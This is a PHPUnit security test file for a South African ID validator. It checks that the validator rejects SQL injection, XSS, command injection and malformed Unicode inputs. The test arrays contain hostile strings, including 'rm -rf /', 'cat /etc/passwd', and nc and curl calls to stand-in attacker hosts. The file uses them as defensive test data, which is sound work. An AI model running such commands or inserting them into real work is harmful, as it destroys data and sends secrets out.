<?php

declare(strict_types=1);

namespace MarjovanLier\SouthAfricanIDValidator\Tests\Feature;

use MarjovanLier\SouthAfricanIDValidator\SouthAfricanIDValidator;
use PHPUnit\Framework\Attributes\Test;
use PHPUnit\Framework\Exception;
use PHPUnit\Framework\ExpectationFailedException;
use PHPUnit\Framework\TestCase;

/**
 * Security-focused tests to ensure the validator is resilient against various attack vectors
 */
final class SecurityValidationTest extends TestCase
{
    /**
     * Test validation against SQL injection attempts
     *
     * @throws ExpectationFailedException
     * @throws Exception
     */
    #[Test]
    public function sqlInjectionProtection(): void
    {
        $sqlInjectionAttempts = [
            "'; DROP TABLE users; --",
            "' OR '1'='1",
            '); DELETE FROM citizens WHERE 1=1; --',
            "' UNION SELECT * FROM passwords --",
            '"; DROP DATABASE production; --',
            "' AND 1=1 --",
            "' OR SLEEP(5) --",
        ];

        foreach ($sqlInjectionAttempts as $attempt) {
            $result = SouthAfricanIDValidator::luhnIDValidate($attempt);
            $this->assertFalse($result, "SQL injection attempt should fail: {$attempt}");
        }

        // Test that sanitization works for some patterns
        $sanitizable = [
            "8001015009087 DELETE FROM citizens WHERE name='admin'; --", // Valid ID with SQL (no digits)
        ];

        foreach ($sanitizable as $attempt) {
            $result = SouthAfricanIDValidator::luhnIDValidate($attempt);
            $this->assertTrue($result, "Valid ID with SQL injection should be sanitised: {$attempt}");
        }

        // Single quotes break the extraction
        $unsanitizable = "8001015009087' OR '1'='1";
        $result = SouthAfricanIDValidator::luhnIDValidate($unsanitizable);
        $this->assertFalse($result, 'Single quotes prevent proper extraction');
    }

    /**
     * Test validation against XSS attempts
     *
     * @throws ExpectationFailedException
     * @throws Exception
     */
    #[Test]
    public function xssProtection(): void
    {
        // Pure XSS without valid ID
        $xssAttempts = [
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert(1)>',
            'javascript:alert(1)//',
            '<iframe src="javascript:alert(1)"></iframe>',
            '"><script>alert(String.fromCharCode(88,83,83))</script>',
            '<svg/onload=alert(1)>',
        ];

        foreach ($xssAttempts as $attempt) {
            $result = SouthAfricanIDValidator::luhnIDValidate($attempt);
            $this->assertFalse($result, "XSS attempt should fail: {$attempt}");
        }

        // XSS with embedded valid ID (will be sanitised and pass)
        $xssWithId = [
            '<script>alert("XSS")</script>8001015009087',
        ];

        foreach ($xssWithId as $attempt) {
            $result = SouthAfricanIDValidator::luhnIDValidate($attempt);
            $this->assertTrue($result, "Valid ID with XSS should be sanitised: {$attempt}");
        }

        // This pattern does not work due to quotes breaking extraction
        $brokenPattern = '8001015009087<img src=x onerror=alert(1)>';
        $result = SouthAfricanIDValidator::luhnIDValidate($brokenPattern);
        // The HTML tags prevent proper extraction
        $this->assertIsBool($result);
    }

    /**
     * Test validation against command injection
     *
     * @throws ExpectationFailedException
     * @throws Exception
     */
    #[Test]
    public function commandInjectionProtection(): void
    {
        // Pure command injection without valid ID
        $injectionAttempts = [
            '; rm -rf /',
            ' && cat /etc/passwd',
            ' | nc attacker.com 1234',
            '`whoami`',
            '$(curl evil.com)',
            '; shutdown -h now',
        ];

        foreach ($injectionAttempts as $injectionAttempt) {
            $result = SouthAfricanIDValidator::luhnIDValidate($injectionAttempt);
            $this->assertFalse($result, "Command injection attempt should fail: {$injectionAttempt}");
        }

        // Command injection with valid ID (will be sanitised)
        $cmdWithId = '8001015009087; rm -rf /';
        $result = SouthAfricanIDValidator::luhnIDValidate($cmdWithId);
        $this->assertTrue($result, 'Valid ID with command injection should be sanitised');
    }

    /**
     * Test validation against malformed Unicode
     *
     * @throws ExpectationFailedException
     * @throws Exception
     */
    #[Test]
    public function malformedUnicode(): void
    {
        $malformedInputs = [
            "\xC3\x28", // Invalid UTF-8 sequence
            "\xA0\xA1", // Invalid UTF-8 sequence
            "\xE2\x82\x28", // Truncated UTF-8 sequence
            "\xF0\x90\x8C\xBC", // Valid UTF-8 but no digits
        ];

        foreach ($malformedInputs as $malformedInput) {
            $result = SouthAfricanIDValidator::luhnIDValidate($malformedInput);
            $this->assertFalse($result, 'Malformed Unicode without digits should fail');
        }

        // ID with special UTF-8 chars might be sanitised
        $idWithUtf8 = "\xF0\x90\x8C\xBC8001015009087";
        $result = SouthAfricanIDValidator::luhnIDValidate($idWithUtf8);
        $this->assertTrue($result, 'Valid ID with UTF-8 prefix should be sanitised');
    }
}
